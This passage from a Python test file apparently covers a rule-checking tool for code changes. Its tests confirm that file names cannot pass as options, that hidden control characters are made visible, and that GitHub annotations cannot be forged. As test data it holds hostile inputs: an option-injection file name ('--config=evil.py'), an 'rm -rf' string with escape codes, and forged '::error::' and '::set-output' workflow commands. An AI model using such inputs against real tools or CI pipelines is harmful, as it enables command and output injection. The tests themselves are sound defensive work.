    got = (fork.root / "args.txt").read_text(encoding="utf-8").split("\n")
    assert sorted(got) == sorted("./--config=evil.py" if n.startswith("-") else n for n in names) and not (fork.root / "pwned").exists()
    assert _quote("--fix").strip("\"'") == "./--fix"


def test_many_files_are_given_to_a_command_in_groups(fork, monkeypatch):
    monkeypatch.setattr("tiffinai.checks.COMMAND_LENGTH", 60)
    write(fork.root, "tools/args.py", "import sys; print('\\n'.join(f'{f}:1: seen' for f in sys.argv[1:])); open('calls', 'a').write('x'); sys.exit(1)\n")
    rule = script_rule(fork, f"{PYTHON} tools/args.py {{files}}")
    for i in range(10):
        write(fork.root, f"app/module_{i}.py", "x = 1\n")
    changes = [c for c in changes_since(fork, find_base(fork).commit) if "module_" in c.path]
    result = check(fork, [rule], changes, lambda c: True)
    assert sorted(v.file for v in result.violations) == [f"app/module_{i}.py" for i in range(10)]
    assert (fork.root / "calls").read_text() == "x" * 4


def test_a_change_to_the_script_a_rule_runs_is_pointed_out(fork, monkeypatch):
    write(fork.root, "tools/lint.py", "import sys; sys.exit(1)\n")
    script_rule(fork, f"{PYTHON} tools/lint.py")
    commit(fork.root, "Add a linter", {}, 1_700_600_000)
    git(fork.root, "push", "-q", "origin", "my-change")
    write(fork.root, "tools/lint.py", "pass\n")  # now it passes everything
    write(fork.root, "app/new.py", "x = 1\n")
    report = run_plan(make_plan(fork, base="origin/my-change", rules_from="base"), lambda c: True)
    assert not report.failed
    assert "[lint] runs tools/lint.py, which this change edits. Look at that yourself: the rule can't judge it." in report.result.notes


def test_hidden_characters_are_shown():
    assert visible("rm -rf x\x1b[2K\rls‮​\tok") == "rm -rf x\\u001b[2K\\u000dls\\u202e\\u200b\tok"


# --- what GitHub shows ---


def test_github_output_cannot_be_forged_by_file_names_or_messages(fork, monkeypatch, tmp_path):
    plan = make_plan(fork)
    plan.changes = [FileChange("a,b::c.py\n::set-output name=x::y", [Hunk(1, ["print(1)"])])]
    rule = Chunk("bad|rule", "x", "r.md", why="Because <b>.", enforce={"kind": "grep", "pattern": "print", "message": "50% [x](http://evil.test)\n::error::forged"})
    plan.chunks = [rule]
    report = run_plan(plan, lambda c: False)
    lines = to_github(report).split("\n")
    assert len(lines) == 2 and lines[0].startswith("::error file=a%2Cb%3A%3Cc.py".replace("%3C", "%3A"))
    assert "%0A::error::forged" in lines[0] and lines[1].startswith("Tiffin AI: 1 problem to fix")
    page = to_markdown(report)
    assert "50% \\[x\\](http" in page and "<b>" not in page and "bad\\|rule" in page and "Why these rules exist" in page


def test_github_format_writes_the_page_for_the_run(fork, monkeypatch, tmp_path):
    page = tmp_path / "summary.md"
    write(fork.root, "app/new.py", "x = 1\nprint('x')\n")
    monkeypatch.setenv("GITHUB_ACTIONS", "true")
    monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(page))
    r = run(fork, monkeypatch, "check", "--format", "github", "--rules-from", "base")
    assert r.exit_code == 1
    assert "::error file=app/new.py,line=2,title=no-print::Use the logger" in r.output
    text = page.read_text(encoding="utf-8")
    assert "| app/new.py:2 | no-print | Use the logger |" in text and "Output belongs in the log." in text
    r = run(fork, monkeypatch, "check", "--format", "github", "--trial")
    assert r.exit_code == 0 and "::warning file=app/new.py" in r.output
    r = run(fork, monkeypatch, "check", "--format", "github", "--base", "gone")
    assert r.exit_code == 2 and r.output.startswith("::error title=Tiffin AI::Nothing was checked. There is no branch")
    data = json.loads(run(fork, monkeypatch, "check", "--format", "json").output)
    assert data["failed"] and data["violations"][0]["line"] == 2 and data["nothing_checked"] == ""
    assert data["violations"][0]["why"] == "Output belongs in the log."


def test_summary_says_what_was_compared(fork):
    commit(fork.root, "Mine", {"app/mine.py": "x = 1\n"}, 1_700_600_000)
    said = summary(run_plan(make_plan(fork, rules_from="base"), lambda c: False))
    tip = run_git(fork.root, "rev-parse", "--short=7", "origin/master").strip()
    assert said == f"No new problems. Checked the new lines of 1 file compared with origin/master, with 1 rule from origin/master ({tip})."
    commit_id = run_git(fork.root, "rev-parse", "origin/master").strip()  # what the action passes
    said = summary(run_plan(make_plan(fork, base=commit_id, rules_from="base"), lambda c: False))
    assert said == f"No new problems. Checked the new lines of 1 file compared with commit {tip}, with 1 rule from commit {tip}."


def test_new_hits_counts_each_old_line_once():
    import re

    change = FileChange("a.py", [Hunk(1, ["f(1)", "f(2)"], ["f(0)"])])
    assert [n for _, n, _ in new_hits(re.compile(r"f\("), [change])] == [2]


def test_a_crash_is_not_taken_for_a_broken_rule(fork, monkeypatch):
    rule = NO_PRINT.replace("Use the logger}", "用 logger}")  # a message the console below can't show
    write(fork.root, ".context/rules/no-print.md", rule)
    write(fork.root, "app/new.py", "print('x')\n")
    env = {**os.environ, "PYTHONIOENCODING": "cp1252", "PYTHONUTF8": "0"}  # as on many Windows computers
    done = subprocess.run(
        [sys.executable, "-m", "tiffinai", "check"], cwd=fork.root, env=env, capture_output=True, text=True, encoding="cp1252"
    )
    assert done.returncode == 1 and "[no-print] \\u7528 logger" in done.stdout and "Traceback" not in done.stderr

    def unreadable(*_args, **_kw):
        raise PermissionError("no access to app/new.py")

    monkeypatch.setattr(contribution, "changes_since", unreadable)
    r = run(fork, monkeypatch, "check")
    assert r.exit_code == 2 and "Nothing was checked. no access" in r.output


def test_json_violations_carry_the_rules_why_or_null(fork, monkeypatch):
    write(fork.root, ".context/rules/no-todo.md", "---\nid: no-todo\npaths: ['**/*.py']\nenforce: {kind: grep, pattern: 'TODO', message: Finish it}\n---\nNo TODO.\n")
    write(fork.root, "app/new.py", "x = 1\nprint('x')  # TODO\n")
    data = json.loads(run(fork, monkeypatch, "check", "--format", "json").output)
    assert {v["rule_id"]: v["why"] for v in data["violations"]} == {"no-print": "Output belongs in the log.", "no-todo": None}


import pytest as _pytest  # noqa: E402

pytestmark = _pytest.mark.slow  # many git repos and processes: skipped by `pytest -m "not slow"`
